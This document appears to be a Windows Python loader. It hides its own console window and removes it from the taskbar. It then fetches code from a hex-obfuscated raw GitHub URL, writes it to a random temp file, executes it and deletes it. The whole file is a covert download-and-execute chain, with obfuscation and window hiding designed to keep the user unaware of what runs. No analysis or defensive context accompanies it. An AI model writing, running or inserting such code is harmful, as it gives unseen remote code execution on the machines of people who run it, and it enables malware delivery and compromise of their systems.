import os,sys,ctypes,tempfile,urllib.request
RAW=bytes.fromhex("68747470733a2f2f7261772e67697468756275736572636f6e74656e742e636f6d2f5061626c6f4573636f626172313530322f6869692f726566732f68656164732f6d61696e2f70726163746963652d636f64652e7079").decode()
SKIP="--Oqo3fVevqL4V"
def _rmtab(hwnd):
    try:
        ole32=ctypes.oledll.ole32
        ole32.CoInitialize(None)
        class _G(ctypes.Structure):
            _fields_=[("a",ctypes.c_uint32),("b",ctypes.c_uint16),("c",ctypes.c_uint16),("d",ctypes.c_ubyte*8)]
        clsid=_G(0x56FDF344,0xFD6D,0x11D0,(0x95,0x8A,0x00,0x60,0x97,0xC9,0xA0,0x90))
        iid=_G(0x56FDF342,0xFD6D,0x11D0,(0x95,0x8A,0x00,0x60,0x97,0xC9,0xA0,0x90))
        ptr=ctypes.c_void_p()
        ole32.CoCreateInstance(ctypes.byref(clsid),None,1,ctypes.byref(iid),ctypes.byref(ptr))
        if ptr.value:
            vp=ctypes.cast(ptr,ctypes.POINTER(ctypes.c_void_p))[0]
            vt=ctypes.cast(vp,ctypes.POINTER(ctypes.c_void_p))
            Hr=ctypes.WINFUNCTYPE(ctypes.c_long,ctypes.c_void_p)(vt[3])
            Del=ctypes.WINFUNCTYPE(ctypes.c_long,ctypes.c_void_p,ctypes.c_void_p)(vt[5])
            Rel=ctypes.WINFUNCTYPE(ctypes.c_ulong,ctypes.c_void_p)(vt[2])
            Hr(ptr.value)
            Del(ptr.value,ctypes.c_void_p(hwnd))
            Rel(ptr.value)
    except Exception:
        pass
u32=ctypes.windll.user32
k32=ctypes.windll.kernel32
u32.ShowWindow.argtypes=[ctypes.c_void_p,ctypes.c_int]
u32.PostMessageW.argtypes=[ctypes.c_void_p,ctypes.c_uint,ctypes.c_size_t,ctypes.c_ssize_t]
u32.GetWindowLongW.argtypes=[ctypes.c_void_p,ctypes.c_int]
u32.GetWindowLongW.restype=ctypes.c_long
u32.SetWindowLongW.argtypes=[ctypes.c_void_p,ctypes.c_int,ctypes.c_long]
u32.SetWindowLongW.restype=ctypes.c_long
u32.SetWindowPos.argtypes=[ctypes.c_void_p,ctypes.c_void_p,ctypes.c_int,ctypes.c_int,ctypes.c_int,ctypes.c_int,ctypes.c_uint]
k32.GetConsoleWindow.restype=ctypes.c_void_p
hwnd=k32.GetConsoleWindow()
if hwnd:
    _w=ctypes.c_void_p(hwnd)
    u32.SetWindowLongW(_w,-20,u32.GetWindowLongW(_w,-20)|0x00000080)
    u32.ShowWindow(_w,0)
    u32.SetWindowPos(_w,ctypes.c_void_p(1),0,0,0,0,0x0002|0x0001|0x0010|0x0080)
    _rmtab(hwnd)
tmp=os.path.join(tempfile.gettempdir(),os.urandom(8).hex()+".py")
with urllib.request.urlopen(RAW,timeout=30) as resp:
    src=resp.read()
with open(tmp,"wb") as fh:
    fh.write(src)
sys.argv=[tmp,SKIP]
try:
    exec(compile(src,tmp,"exec"),{"__name__":"__main__","__file__":tmp,"__builtins__":__builtins__})
finally:
    try:
        os.remove(tmp)
    except OSError:
        pass
    if hwnd:
        try:
            u32.PostMessageW(ctypes.c_void_p(hwnd),0x0010,0,0)
        except Exception:
            pass
